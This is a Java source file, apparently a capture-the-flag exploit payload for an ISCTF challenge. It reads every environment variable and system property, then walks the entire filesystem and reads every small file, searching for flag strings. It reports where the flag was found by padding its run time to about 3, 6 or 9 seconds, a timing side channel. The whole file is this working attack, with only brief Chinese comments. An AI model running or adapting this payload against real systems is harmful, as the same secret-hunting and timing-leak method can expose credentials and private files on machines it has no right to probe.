import java.util.*;
import java.io.*;
import java.nio.file.*;
import java.nio.file.attribute.BasicFileAttributes;

public class Locate {
    public static void open() {
        final int[] src = { 0 };   // 0=没命中, 1=ENV, 2=FILE
        long t0 = System.nanoTime();

        // 1) 环境变量 + 系统属性
        for (String v : System.getenv().values()) hit(v, src, 1);
        for (String k : System.getProperties().stringPropertyNames())
            hit(System.getProperty(k), src, 1);

        // 2) ENV 没中才扫文件
        if (src[0] == 0) {
            try {
                Files.walkFileTree(Paths.get("/"), new SimpleFileVisitor<Path>() {
                    @Override
                    public FileVisitResult preVisitDirectory(Path d, BasicFileAttributes a) {
                        String s = d.toString();
                        if (s.startsWith("/proc") || s.startsWith("/sys") || s.startsWith("/dev"))
                            return FileVisitResult.SKIP_SUBTREE;
                        return FileVisitResult.CONTINUE;
                    }
                    @Override
                    public FileVisitResult visitFile(Path p, BasicFileAttributes a) {
                        if (a.size() > 500000) return FileVisitResult.CONTINUE;
                        try {
                            String c = new String(Files.readAllBytes(p), "UTF-8");
                            if (c.contains("ISCTF{") || c.toLowerCase().contains("flag{")) {
                                src[0] = 2;
                                return FileVisitResult.TERMINATE;
                            }
                        } catch (Throwable t) {}
                        return FileVisitResult.CONTINUE;
                    }
                });
            } catch (Throwable t) {}
        }

        // 3) 把来源编码进耗时。关键:扣掉扫描耗时,把 t 钉死在目标档位
        try {
            long scanMs = (System.nanoTime() - t0) / 1000000L;
            long target = src[0] == 1 ? 3000L : (src[0] == 2 ? 6000L : 9000L);
            long rest = target - scanMs;
            if (rest > 0) Thread.sleep(rest);
        } catch (Throwable t) {}
    }

    static void hit(String v, int[] src, int tag) {
        if (src[0] != 0 || v == null) return;
        if (v.contains("ISCTF{") || v.toLowerCase().contains("flag{")) src[0] = tag;
    }
}
